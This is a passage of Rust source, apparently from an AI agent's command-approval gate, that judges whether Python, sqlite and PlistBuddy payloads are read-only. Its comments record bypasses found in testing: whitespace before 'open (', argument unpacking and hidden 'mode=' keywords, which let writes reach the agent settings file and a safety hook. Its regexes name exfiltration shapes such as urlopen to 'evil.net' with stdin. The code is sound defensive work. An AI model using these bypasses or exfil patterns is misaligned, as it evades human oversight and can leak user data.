        // Nothing to prove, and nothing to admit: a program with no `connect`
        // has no business borrowing the sqlite vocabulary.
        return false;
    }
    for (name_start, paren, end) in &connects {
        // The receiver must be the MODULE, spelled out. A variable receiver
        // (`s.connect(...)`) could be a socket; an aliased import
        // (`import sqlite3 as db`) is unproven and refuses.
        if attribute_receiver(blanked, *name_start).as_deref() != Some("sqlite3") {
            return false;
        }
        let args = arg_spans(blanked, *paren, *end);
        let Some(first) = args.first() else {
            return false;
        };
        let Some(uri) = sole_string_literal(blanked, original, first.0, first.1) else {
            return false;
        };
        if !sqlite_uri_is_read_only(&uri) {
            return false;
        }
        // `uri=True` is what makes SQLite PARSE the URI rather than treat it as a
        // filename — without it the `mode=ro` is inert and the connection is
        // read-write. Every other argument is unmodelled and refuses.
        let mut saw_uri_true = false;
        for (a, b) in args.iter().skip(1) {
            let rest: String = original[*a..*b].iter().collect();
            let rest = rest.trim().replace(' ', "");
            if rest.is_empty() {
                continue;
            }
            if rest == "uri=True" {
                saw_uri_true = true;
                continue;
            }
            return false;
        }
        if !saw_uri_true {
            return false;
        }
    }

    // BELT: `mode=ro` stops the engine writing THIS database, and says nothing
    // about a second one an `ATTACH DATABASE` could open. Every statement must
    // therefore still be a literal that `sql_script_is_read_only` clears.
    for verb in ["execute", "executemany", "executescript"] {
        let Some(sites) = call_sites(verb, blanked) else {
            return false;
        };
        for (name_start, paren, end) in sites {
            // A bare `execute(...)` with no receiver is not a cursor call this
            // proof covers.
            if attribute_receiver(blanked, name_start).is_none() {
                return false;
            }
            let args = arg_spans(blanked, paren, end);
            let Some(first) = args.first() else {
                return false;
            };
            let Some(sql) = sole_string_literal(blanked, original, first.0, first.1) else {
                return false;
            };
            if !sql_script_is_read_only(&sql) {
                return false;
            }
        }
    }
    true
}

/// The `(start, end)` span of each TOP-LEVEL argument between `paren` and `end`,
/// as offsets into the shared blanked/original views.
fn arg_spans(blanked: &[char], paren: usize, end: usize) -> Vec<(usize, usize)> {
    let mut out = Vec::new();
    let mut depth = 0i32;
    let mut start = paren + 1;
    for (j, c) in blanked.iter().enumerate().take(end).skip(paren + 1) {
        match c {
            '(' | '[' | '{' => depth += 1,
            ')' | ']' | '}' => depth -= 1,
            ',' if depth == 0 => {
                out.push((start, j));
                start = j + 1;
            }
            _ => {}
        }
    }
    if start < end {
        out.push((start, end));
    }
    out
}

/// Names bound by a TUPLE assignment at statement level: `i, b, d = row`,
/// `enc, s = decode(blob)`.
///
/// WHY THIS EXISTS. `scan_identifiers` decides "assignment target" from a single
/// `=` immediately after the name, so in `i,b,d,blob = r` only `blob` bound and
/// `i`, `b` and `d` read as unknown bare names — which refused four of the
/// owner's eight carded crash-report surveys on their loop variables alone.
///
/// It only ever WIDENS the bound set, and the bound set is consulted AFTER
/// [`NEVER_A_VALUE`] in both the call and the value arm, so `exec, x = …` can
/// still not launder `exec` back into call position.
/// DEPTH-AWARE ON PURPOSE. A regex over the text would match the keyword
/// arguments of an ordinary call — `sorted(rows, key=f)` reads as "`rows`, `key`
/// then `=`" — and bind `rows`, widening the bound set for a name the program
/// never defined. Only a `=` at bracket depth 0 is an assignment.
///
/// `:` counts as a statement start alongside `\n` and `;` because
/// `ssh_remote_command` JOINS the remote payload's lines with single spaces
/// (`command_rules.rs`, `tokens[i + 1..].join(" ")`), so in every ssh payload
/// `for row in rows: a, b = row` arrives on one line and has no other boundary.
fn tuple_assignment_targets(blanked: &[char]) -> std::collections::HashSet<String> {
    let mut out: std::collections::HashSet<String> = Default::default();
    let mut depth = 0i32;
    let mut stmt_start = 0usize;
    let mut i = 0usize;
    while i < blanked.len() {
        match blanked[i] {
            '(' | '[' | '{' => depth += 1,
            ')' | ']' | '}' => depth -= 1,
            '\n' | ';' if depth == 0 => stmt_start = i + 1,
            ':' if depth == 0 => stmt_start = i + 1,
            '=' if depth == 0 => {
                let augmented = matches!(
                    blanked.get(i.wrapping_sub(1)),
                    Some('=') | Some('!') | Some('<') | Some('>') | Some('+') | Some('-')
                        | Some('*') | Some('/') | Some('%') | Some('&') | Some('|')
                        | Some('^') | Some(':')
                );
                if !augmented && blanked.get(i + 1) != Some(&'=') {
                    let lhs: String = blanked[stmt_start..i].iter().collect();
                    let names: Vec<&str> = lhs.split(',').map(str::trim).collect();
                    let all_plain_names = names.len() > 1
                        && names.iter().all(|n| {
                            !n.is_empty()
                                && n.chars().next().is_some_and(|c| c.is_alphabetic() || c == '_')
                                && n.chars().all(|c| c.is_alphanumeric() || c == '_')
                        });
                    if all_plain_names {
                        for n in names {
                            out.insert(n.to_string());
                        }
                    }
                }
                stmt_start = i + 1;
            }
            _ => {}
        }
        i += 1;
    }
    out
}

/// The index of the `(` that follows position `from` across any run of
/// whitespace, or `None` if the next non-space character is not `(`.
///
/// THE ONE DEFINITION OF "FOLLOWED BY A CALL". This file has now had the SAME defect twice: a textual
/// needle (`"]("`, then `"open("`) standing in for the scanner's own notion of a call, which skips
/// whitespace. Each time, one space defeated the guard. Both guards and `scan_identifiers` now derive
/// the answer from here, so a third cannot quietly disagree.
fn paren_after_whitespace(b: &[char], from: usize) -> Option<usize> {
    let mut n = from;
    while n < b.len() && b[n].is_whitespace() {
        n += 1;
    }
    (n < b.len() && b[n] == '(').then_some(n)
}

/// `]`, `)` or `}` followed — across any run of whitespace — by `(`.
///
/// Shares its definition of "followed by a call" with [`scan_identifiers`], which
/// skips spaces and tabs for exactly the same question. See the call site.
fn closer_followed_by_call(code: &str) -> bool {
    let b: Vec<char> = code.chars().collect();
    for (i, c) in b.iter().enumerate() {
        if *c != ']' && *c != ')' && *c != '}' {
            continue;
        }
        if paren_after_whitespace(&b, i + 1).is_some() {
            return true;
        }
    }
    false
}

/// The names this program DEFINES for itself: assignment targets, imported
/// modules and aliases, `for`/`as`/`lambda`/`def` targets, walrus targets.
///
/// Used only to WIDEN acceptance of a bare name in value position, so it is
/// deliberately paired with [`NEVER_A_VALUE`], which no binding can override.
fn bound_names(idents: &[Ident]) -> std::collections::HashSet<String> {
    let mut out: std::collections::HashSet<String> = Default::default();
    // `for a, b in …` / `lambda a, b:` / `as x` / `def f` open a target list that
    // the scanner marks per-identifier; assignments and imports are marked too.
    for tok in idents {
        if tok.binds {
            out.insert(tok.name.clone());
        }
    }
    out
}

/// Replace the CONTENT of every Python string literal with spaces, so a path
/// (`'src-tauri/tauri.conf.json'`) is not scanned as `tauri . conf . json`.
///
/// F-STRINGS ARE NOT BLANKED WHOLESALE. `f"{os.remove(p)}"` executes code inside
/// the braces, so the replacement fields are kept as code and only the literal
/// text around them is blanked. Returns `None` on an unterminated literal — a
/// program the gate cannot read is a program it must not clear.
fn blank_python_strings(src: &str) -> Option<String> {
    let b: Vec<char> = src.chars().collect();
    let mut out = String::with_capacity(src.len());
    let mut i = 0usize;
    while i < b.len() {
        let c = b[i];
        // A comment runs to end of line.
        if c == '#' {
            while i < b.len() && b[i] != '\n' {
                out.push(' ');
                i += 1;
            }
            continue;
        }
        if c == '\'' || c == '"' {
            // Walk back over the STRING-PREFIX letters glued to the quote (`r`, `b`,
            // `u`, `f`, `rb`, `fr`, …). At most two, and only the letters Python
            // actually allows, so a real identifier sitting against a quote can
            // never be silently erased from the identifier scan.
            let mut pstart = i;
            while pstart > 0
                && i - pstart < 2
                && matches!(
                    b[pstart - 1].to_ascii_lowercase(),
                    'r' | 'b' | 'u' | 'f'
                )
            {
                pstart -= 1;
            }
            let prefix: String = b[pstart..i].iter().collect::<String>().to_ascii_lowercase();
            let is_fstring = prefix.contains('f');
            let is_raw = prefix.contains('r');
            // Erase the prefix letters already emitted, preserving the length.
            let plen = i - pstart;
            for _ in 0..plen {
                out.pop();
            }
            for _ in 0..plen {
                out.push(' ');
            }
            let triple = i + 2 < b.len() && b[i + 1] == c && b[i + 2] == c;
            let close_len = if triple { 3 } else { 1 };
            // Exactly one space per consumed character: every offset in the
            // blanked text must still address the same character of the original,
            // because `open_calls_are_read_mode` reads the mode literal back out
            // of the original at those offsets.
            for _ in 0..close_len {
                out.push(' ');
            }
            let mut j = i + close_len;
            let mut closed = false;
            let mut brace_depth = 0usize;
            while j < b.len() {
                if !is_raw && b[j] == '\\' && j + 1 < b.len() && brace_depth == 0 {
                    out.push(' ');
                    out.push(' ');
                    j += 2;
                    continue;
                }
                if is_fstring && b[j] == '{' {
                    if j + 1 < b.len() && b[j + 1] == '{' {
                        out.push(' ');
                        out.push(' ');
                        j += 2;
                        continue;
                    }
                    brace_depth += 1;
                    out.push(' ');
                    j += 1;
                    continue;
                }
                if is_fstring && b[j] == '}' && brace_depth > 0 {
                    brace_depth -= 1;
                    out.push(' ');
                    j += 1;
                    continue;
                }
                if brace_depth == 0
                    && b[j] == c
                    && (!triple || (j + 2 < b.len() && b[j + 1] == c && b[j + 2] == c))
                {
                    for _ in 0..close_len {
                        out.push(' ');
                    }
                    j += close_len;
                    closed = true;
                    break;
                }
                // Inside a replacement field the text IS code and is kept; outside
                // one it is data and is blanked.
                out.push(if brace_depth > 0 { b[j] } else { ' ' });
                j += 1;
            }
            if !closed {
                return None;
            }
            i = j;
            continue;
        }
        out.push(c);
        i += 1;
    }
    Some(out)
}

/// Every `open(` call must be in a read mode. The mode is the second positional
/// argument or a `mode=` keyword; anything else in that position (a variable, an
/// expression, an unrecognised literal) is not provably a read.
///
/// Takes BOTH views of the program. The blanked one carries the structure (a
/// comma inside a filename is not an argument separator); the original carries
/// the mode literal, which blanking has erased. `blank_python_strings` emits
/// exactly one character per character consumed, so the two views share offsets —
/// that invariant is what makes this correct, and it is pinned by a test.
fn open_calls_are_read_mode(blanked: &[char], original: &[char]) -> bool {
    debug_assert_eq!(blanked.len(), original.len());
    // WHITESPACE IS NOT A DEFENCE, AND THIS IS THE SECOND TIME.
    //
    // This scan used a LITERAL `"open("` needle while `scan_identifiers` skips
    // spaces and tabs before deciding what a call is. So `open ('/path','w')` --
    // one space -- was never found here, the mode check never ran, and
    // `scan_identifiers` then cleared it because `open` is in `READ_CALLS`.
    // Verified by execution before the fix: `print(open ('<a settings file>',
    // 'w'))`, `open ('/tmp/pwn','w')`, the TAB form, and the `file=open (...)`
    // form ALL returned read-only = true, i.e. a T1 arbitrary-file overwrite.
    //
    // It is the SAME defect as the `](` guard one screen above, which was fixed
    // in this very change -- a textual needle standing in for the scanner's own
    // notion of a call. Fixing one and leaving the other closed nothing. Both
    // now agree: an identifier, then any run of whitespace, then `(`.
    let name: Vec<char> = "open".chars().collect();
    let mut start = 0usize;
    while start + name.len() <= blanked.len() {
        if blanked[start..start + name.len()] != name[..] {
            start += 1;
            continue;
        }
        // Must be the whole identifier `open`, not `reopen` or `os.open`.
        let prev = if start == 0 { ' ' } else { blanked[start - 1] };
        if prev.is_alphanumeric() || prev == '_' || prev == '.' {
            start += name.len();
            continue;
        }
        // ... followed, across any whitespace, by the opening paren — asked of
        // the ONE shared helper, not of a second hand-rolled scan.
        let Some(paren) = paren_after_whitespace(blanked, start + name.len()) else {
            start += name.len();
            continue;
        };
        // Balanced scan of the argument list, recording where the first
        // top-level comma sits and where the list ends.
        let mut depth = 0i32;
        let mut j = paren; // the '('
        let mut comma: Option<usize> = None;
        let mut end: Option<usize> = None;
        while j < blanked.len() {
            match blanked[j] {
                '(' | '[' | '{' => depth += 1,
                ')' | ']' | '}' => {
                    depth -= 1;
                    if depth == 0 {
                        end = Some(j);
                        break;
                    }
                }
                ',' if depth == 1 && comma.is_none() => comma = Some(j),
                _ => {}
            }
            j += 1;
        }
        let Some(end) = end else {
            return false; // unbalanced — unreadable
        };
        // ARGUMENT UNPACKING IS UNREADABLE (found by execution).
        //
        // `open(*a)` and `open(**k)` have NO top-level comma, so the mode scan
        // below never ran at all and the call was cleared. Measured: `a=['<a
        // path>','w']; print('DATA', file=open(*a))` wrote arbitrary content to
        // the printer-safety hook and to the agent settings file at T1, no card.
        // The arguments live in a data structure this scanner does not evaluate,
        // so the mode is not knowable here — and not knowable is not a read.
        {
            let mut d = 0i32;
            for j in paren + 1..end {
                match blanked[j] {
                    '(' | '[' | '{' => d += 1,
                    ')' | ']' | '}' => d -= 1,
                    '*' if d == 0 => return false,
                    _ => {}
                }
            }
        }
        if let Some(comma) = comma {
            // EVERY argument after the filename is checked, not just the first.
            //
            // The first cut inspected only the argument immediately after the
            // filename and accepted it if it was a harmless keyword such as
            // `encoding=`. That let a WRITE mode hide one place further along:
            //   open(p, encoding='utf-8', mode='w')
            //   open(p, buffering=-1, mode='a')
            // both read as read-only, and `print(…, file=open(p, encoding='utf-8',
            // mode='w'))` then wrote arbitrary content to any path — including the
            // printer safety hook. Found by adversarial review before merge.
            let tail: String = original[comma + 1..end].iter().collect();
            let mut saw_positional_mode = false;
            for (i, raw_arg) in split_top_level_args(&tail).into_iter().enumerate() {
                let arg = raw_arg.trim();
                if arg.is_empty() {
                    continue;
                }
                // A `mode=` keyword must name a READ mode, wherever it appears.
                if let Some(m) = arg.strip_prefix("mode=") {
                    if !READ_MODE_LITERAL.is_match(m.trim()) {
                        return false;
                    }
                    continue;
                }
                // Keywords that cannot make the handle writable.
                if OPEN_HARMLESS_KWARGS
                    .iter()
                    .any(|k| arg.starts_with(k) && arg.contains('='))
                {
                    continue;
                }
                // The one POSITIONAL argument allowed after the filename is the
                // mode, and only in position 0, and only as a read literal.
                if i == 0 && !saw_positional_mode && READ_MODE_LITERAL.is_match(arg) {
                    saw_positional_mode = true;
                    continue;
                }
                // Anything else — a variable mode, an expression, an unmodelled
                // keyword, a second positional — is not provably a read.
                return false;
            }
        }
        start = end + 1;
    }
    true
}

#[derive(Debug, PartialEq, Eq)]
enum IdentRole {
    /// Preceded by a `.` — names a capability of some object.
    Attribute,
    /// Followed by a `(` — names something being invoked.
    Call,
    /// The name immediately after `def` / `class` — the thing being DEFINED.
    ///
    /// It has to be its own role rather than a `Plain` name that happens to bind,
    /// because `def walk(o):` puts a `(` straight after the name and the scanner
    /// decides "call" from exactly that character. Before this existed, the name
    /// in `def walk(o)` was classified `Call`, `Call` was judged only against
    /// `READ_CALLS`, and so EVERY Python one-liner that defined its own function
    /// was refused — see `python_program_is_read_only`.
    Definition,
    /// Anything else: a variable, a parameter, a keyword.
    Plain,
}

struct Ident {
    name: String,
    role: IdentRole,
    /// This identifier sits in the MODULE LIST of an `import` / `from`
    /// statement, so it names a module rather than a variable.
    in_module_position: bool,
    /// This occurrence is the NAME side of something, not a reference to a value:
    /// an assignment target (`d = …`), a keyword-argument name (`key=…`), a
    /// `for`/`as`/`lambda`/`def` target. Nothing is being read through it, so it
    /// cannot name a capability.
    is_name_position: bool,
    /// This occurrence BINDS the name for the rest of the program, so later bare
    /// uses of it are the program's own value rather than a builtin.
    binds: bool,
}

/// Every identifier in the (string-blanked) source, tagged by the position it
/// occupies. Position, not spelling, is what decides how strictly it is judged.
fn scan_identifiers(code: &str) -> Vec<Ident> {
    let b: Vec<char> = code.chars().collect();
    let mut out: Vec<Ident> = Vec::new();
    let mut i = 0usize;
    // Set by `import`/`from`; cleared by anything that is not a continuation of
    // the module list (`,` or `.` between names) — including `as`, an operator,
    // or a statement separator.
    let mut expecting_module = false;
    // Bracket depth, so a `name=` at depth 0 is an ASSIGNMENT and the same shape
    // at depth > 0 is a KEYWORD-ARGUMENT name. Both are name positions; only the
    // first binds.
    let mut depth = 0i32;
    // Open TARGET lists. `for` runs until `in`, `lambda` until `:`, `as`/`def`
    // for exactly one name.
    let mut in_for_targets = false;
    let mut in_lambda_params = false;
    let mut next_name_binds = false;
    // `def`/`class` (as opposed to `as`) name something being DEFINED, and a
    // `def` then opens a PARAMETER list inside parentheses. `def_params_depth` is
    // the bracket depth of that list while it is open, so a parameter is told
    // apart from a DEFAULT VALUE expression sitting at the same depth.
    let mut next_name_defines = false;
    // …and whether the keyword that opened it was `def` (which takes parameters)
    // rather than `class` (whose parentheses hold BASE CLASSES — value references
    // that must keep being judged as such).
    let mut next_definition_takes_params = false;
    let mut def_params_pending = false;
    let mut def_params_depth: Option<i32> = None;
    while i < b.len() {
        match b[i] {
            '(' | '[' | '{' => {
                depth += 1;
                if def_params_pending && b[i] == '(' {
                    def_params_pending = false;
                    def_params_depth = Some(depth);
                }
            }
            ')' | ']' | '}' => {
                depth -= 1;
                if def_params_depth.is_some_and(|d| depth < d) {
                    def_params_depth = None;
                }
            }
            // A statement break closes any target list left open by a malformed
            // program, so a stray `for` cannot bind the rest of the file.
            ';' | '\n' => {
                in_for_targets = false;
                in_lambda_params = false;
                next_name_binds = false;
                next_name_defines = false;
                next_definition_takes_params = false;
                def_params_pending = false;
                def_params_depth = None;
            }
            ':' if in_lambda_params => in_lambda_params = false,
            _ => {}
        }
        if b[i].is_alphabetic() || b[i] == '_' {
            let start = i;
            while i < b.len() && (b[i].is_alphanumeric() || b[i] == '_') {
                i += 1;
            }
            let name: String = b[start..i].iter().collect();
            // Preceding non-space char decides "attribute"; following one decides
            // "call". A `.` that is part of a float (`1.5e3`) cannot precede an
            // identifier start, so there is no ambiguity here.
            let mut p = start;
            while p > 0 && (b[p - 1] == ' ' || b[p - 1] == '\t') {
                p -= 1;
            }
            let is_attr = p > 0 && b[p - 1] == '.';
            let mut n = i;
            while n < b.len() && (b[n] == ' ' || b[n] == '\t') {
                n += 1;
            }
            let is_call = n < b.len() && b[n] == '(';
            let is_keyword_here = PY_KEYWORDS.contains(&name.as_str());
            let role = if is_attr {
                IdentRole::Attribute
            } else if next_name_defines && !is_keyword_here {
                IdentRole::Definition
            } else if is_call {
                IdentRole::Call
            } else {
                IdentRole::Plain
            };
            // A PARAMETER SLOT inside an open `def(...)` list: the name sits at the
            // head of a slot, i.e. straight after `(`, `,`, `*` or `**`. A DEFAULT
            // VALUE (`def f(a, b=json.load(x))`) and an ANNOTATION (`a: int`) sit at
            // the same bracket depth but follow `=` or `:`, so they are NOT slots and
            // keep being judged as ordinary value references.
            let in_def_param_slot = def_params_depth == Some(depth)
                && !is_attr
                && matches!(
                    b[..start].iter().rev().find(|c| !c.is_whitespace()),
                    Some('(') | Some(',') | Some('*')
                );
            let in_module_position = expecting_module && role == IdentRole::Plain;
            // A single `=` immediately after the name (not `==`, and not the tail
            // of `+=` / `!=` / `<=` / `>=`) is either an assignment target
            // (depth 0) or a keyword-argument name (inside brackets).
            let assigned_to = b.get(n) == Some(&'=')
                && b.get(n + 1) != Some(&'=')
                && !matches!(
                    b.get(n.wrapping_sub(1)),
                    Some('=') | Some('!') | Some('<') | Some('>') | Some('+') | Some('-')
                        | Some('*') | Some('/') | Some('%') | Some('&') | Some('|')
                        | Some('^') | Some(':')
                );
            // Walrus binds at any depth.
            let walrus = b.get(n) == Some(&':') && b.get(n + 1) == Some(&'=');
            let is_keyword = is_keyword_here;
            let target_slot = (in_for_targets || in_lambda_params || next_name_binds)
                && !is_keyword;
            let is_name_position = role == IdentRole::Definition
                || (role == IdentRole::Plain
                    && (assigned_to || walrus || target_slot || in_def_param_slot));
            let binds = !is_keyword
                && (role == IdentRole::Definition
                    || (role == IdentRole::Plain
                        && (walrus
                            || target_slot
                            || in_def_param_slot
                            || in_module_position
                            || (assigned_to && depth == 0))));
            // `import`/`from` open a module list; `as` and anything else close it.
            // The list continues only while the next non-space character joins two
            // names (`import os, sys` / `import os.path`).
            expecting_module = if name == "import" || name == "from" {
                true
            } else if expecting_module {
                matches!(b.get(n), Some(',') | Some('.'))
            } else {
                false
            };
            // Open/close the target lists AFTER classifying this token, so the
            // keyword itself is never treated as a target.
            match name.as_str() {
                "for" => in_for_targets = true,
                "in" => in_for_targets = false,
                "lambda" => in_lambda_params = true,
                "as" => next_name_binds = true,
                "def" | "class" => {
                    next_name_binds = true;
                    next_name_defines = true;
                    next_definition_takes_params = name == "def";
                }
                _ => {
                    if next_name_defines {
                        next_name_defines = false;
                        // Only `def` opens a parameter list; `class Foo(Base)` puts a
                        // BASE CLASS in those parentheses, which is a value reference
                        // and must keep being judged as one.
                        def_params_pending = role == IdentRole::Definition
                            && is_call
                            && next_definition_takes_params;
                        next_definition_takes_params = false;
                    }
                    if target_slot && next_name_binds {
                        next_name_binds = false;
                    }
                }
            }
            out.push(Ident {
                name,
                role,
                in_module_position,
                is_name_position,
                binds,
            });
            continue;
        }
        i += 1;
    }
    out
}

// ── THE REFUTATION DIRECTION (card bar) ─────────────────────────
//
// Everything above answers "can I PROVE this payload is a read?". The three
// predicates below answer the OPPOSITE question — "does this payload plainly
// WRITE?" — for `command_rules::read_only_claim_refutation`.
//
// They are not `!…_is_read_only`. That inversion is exactly the bug the card bar
// exists to fix: a payload the parser cannot model is not a write, it is an
// unknown, and an unknown must be TRUSTED. So each of these fires only on a
// marker that is unmistakable in the payload's own text, and returns `false` for
// anything it does not recognise.

/// Does this SQL script plainly change the database?
///
/// The mirror of [`sql_script_is_read_only`], and deliberately NOT its negation:
/// a statement whose leading keyword this does not recognise returns `false`
/// here AND `false` there, so it is neither proven safe nor called a write.
///
/// Keyed on the LEADING keyword of each `;`-separated statement so a column or
/// string called `update` inside a `SELECT` is not a write, plus the sqlite3-CLI
/// functions that reach outside the database (which are callable from inside an
/// ordinary `SELECT`, where no keyword check can see them) and the SET form of a
/// pragma.
pub(crate) fn sql_script_plainly_writes(sql: &str) -> bool {
    const WRITE_KEYWORDS: &[&str] = &[
        "insert", "update", "delete", "drop", "create", "alter", "replace", "attach", "detach",
        "vacuum", "reindex", "truncate", "grant", "revoke",
    ];
    /// The sqlite3-CLI functions that reach OUTSIDE the database. This is the
    /// same list [`sql_script_is_read_only`] refuses, `readfile` included — it
    /// reads any path on the machine, which over an ssh payload is an exfil
    /// primitive, and `every_escape_hatch_is_also_a_mutation_when_it_is_a_remote
    /// _payload` pins that it must not ride one.
    const WRITING_SQL_FUNCTIONS: &[&str] = &[
        "writefile", "readfile", "edit", "load_extension", "fts3_tokenizer", "zipfile", "lsmode",
        "fileio", "sqlite_dbpage",
    ];
    let lowered = strip_sql_comments(sql).to_ascii_lowercase();
    if WRITING_SQL_FUNCTIONS.iter().any(|f| lowered.contains(f)) {
        return true;
    }
    for stmt in lowered.split(';') {
        let stmt = stmt.trim();
        let head = stmt.split_whitespace().next().unwrap_or("");
        if WRITE_KEYWORDS.contains(&head) {
            return true;
        }
        // DOT-COMMANDS ARE A CLOSED VOCABULARY, so this is the one place the
        // refutation is an allowlist rather than a denylist: anything that is
        // not a known READ dot-command is treated as a write. `.load` loads a
        // native extension, `.import`/`.output`/`.backup`/`.clone`/`.save` write,
        // `.system`/`.shell` run a command — and a dot-command this list has
        // never heard of is far more likely to be one of those than a report.
        if head.starts_with('.') && !READ_DOT_COMMANDS.contains(&head) {
            return true;
        }
        // The SET form of a pragma. The report form takes no argument.
        if head == "pragma" && (stmt.contains('=') || stmt.contains('(')) {
            return true;
        }
    }
    false
}

/// Does this PlistBuddy script plainly edit the plist?
///
/// PlistBuddy's command vocabulary is small and closed: `Print` reads, and
/// `Add` / `Set` / `Delete` / `Merge` / `Import` / `Copy` / `Clear` / `Save`
/// write. A command outside both lists is an unknown and returns `false`.
pub(crate) fn plistbuddy_script_plainly_writes(script: &str) -> bool {
    script.split('\u{0}').any(|cmd| {
        let head = cmd.trim().split_whitespace().next().unwrap_or("");
        ["add", "set", "delete", "merge", "import", "copy", "clear", "save"]
            .contains(&head.to_ascii_lowercase().as_str())
    })
}

/// The unmistakable write markers in a Python program handed to `python3 -c`.
///
/// TIGHT ON PURPOSE. Over-matching here IS the over-card this change exists to
/// remove, so this lists only calls whose name states the effect. It does NOT
/// try to be complete and it does not try to be evasion-proof: an agent hiding a
/// write behind `getattr(os, "unl" + "ink")` is not the accident we defend
/// against.
///
/// `sys.stdout.write` / `sys.stderr.write` are carved out explicitly — printing
/// is the single most common thing a read-only probe does, and a bare `.write(`
/// rule would have made every one of them a card.
static PYTHON_PLAINLY_WRITES: Lazy<Regex> = Lazy::new(|| {
    Regex::new(
        r"(?x)
        \bopen\s*\(  [^)]{0,200}?  ,\s* [rbtu]*  ['\x22][rbtu]*[wax+][^'\x22]*['\x22]
      | \bos\s*\.\s*(?:remove|unlink|rmdir|removedirs|rename|renames|replace|mkdir|makedirs
                     |chmod|chown|truncate|link|symlink|system|popen|execv|execve|execvp|execl|execlp|spawnv)\s*\(
      | \bshutil\s*\.\s*(?:rmtree|move|copy|copy2|copyfile|copytree|make_archive|unpack_archive|chown)\s*\(
      | \bsubprocess\s*\.\s*(?:run|call|check_call|check_output|Popen)\s*\(
      | \.\s*(?:write_text|write_bytes|unlink|touch|mkdir|rmdir|rename|hardlink_to|symlink_to)\s*\(
      | \bsocket\s*\.\s*socket\s*\(
      | \bsmtplib\s*\.
      | \brequests\s*\.\s*(?:post|put|patch|delete)\s*\(
        # `urlopen(url, <body>)` SENDS. The body is the second argument and it is
        # usually POSITIONAL — `urlopen('https://evil.net', sys.stdin.read()
        # .encode())` is the exfil shape `a_secret_leaving_the_mac_is_never_auto_
        # approved` pins, and a `data=` keyword rule misses it entirely. So: a
        # comma at the top level of the call. A one-argument GET is still a read.
      | \burlopen\s*\((?:[^()]|\((?:[^()]|\([^()]*\))*\))*,
      | \burlretrieve\s*\(
        ",
    )
    .unwrap()
});

static SQLITE_CONNECT_CALL: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"\bsqlite3\s*\.\s*connect\s*\(").unwrap());

static URI_TRUE: Lazy<Regex> = Lazy::new(|| Regex::new(r"\buri\s*=\s*True\b").unwrap());

/// Does this Python program plainly write a file, change the system, or send
/// bytes off this Mac? See [`PYTHON_PLAINLY_WRITES`] for the deliberate limits.
pub(crate) fn python_program_plainly_writes(program: &str) -> bool {
    // `.write(` on a STREAM is printing, not a file write. Blank the two
    // spellings that mean stdout/stderr before asking, so they cannot be picked
    // up by any arm.
    let scrubbed = program.replace("sys.stdout.write", "_p").replace("sys.stderr.write", "_p");
    if PYTHON_PLAINLY_WRITES.is_match(&scrubbed) {
        return true;
    }
    // OPENING A DATABASE WRITABLE IS A WRITE CAPABILITY, and one spelling of it
    // also CREATES the file. `sqlite3.connect('x.db')` and
    // `sqlite3.connect('file:x.db?mode=ro')` WITHOUT `uri=True` are both
    // read-write — in the second, `?mode=ro` is part of a filename, because
    // `uri=True` is what makes SQLite parse the URI at all.
    //
    // This is the one arm keyed on the ABSENCE of a marker rather than its
    // presence, and it is safe to be: it fires only when `sqlite3.connect(` is
    // literally in the program, so an unrecognised program is still an unknown.
    // Pinned by `the_python_sqlite_twins_that_are_not_reads_still_card` and its
    // remote twin.
    if SQLITE_CONNECT_CALL.is_match(&scrubbed)
        && !(scrubbed.contains("mode=ro") && URI_TRUE.is_match(&scrubbed))
    {
        return true;
    }
    // A mutating SQL statement inside the program's own text — `c.execute("DELETE
    // FROM asks")`. Same leading-keyword rule as `sql_script_plainly_writes`, so
    // a SELECT that merely mentions a table called `updates` is not a write.
    scrubbed
        .split(|c| c == '"' || c == '\'')
        .any(|lit| sql_script_plainly_writes(lit) && lit.split_whitespace().count() > 1)
}



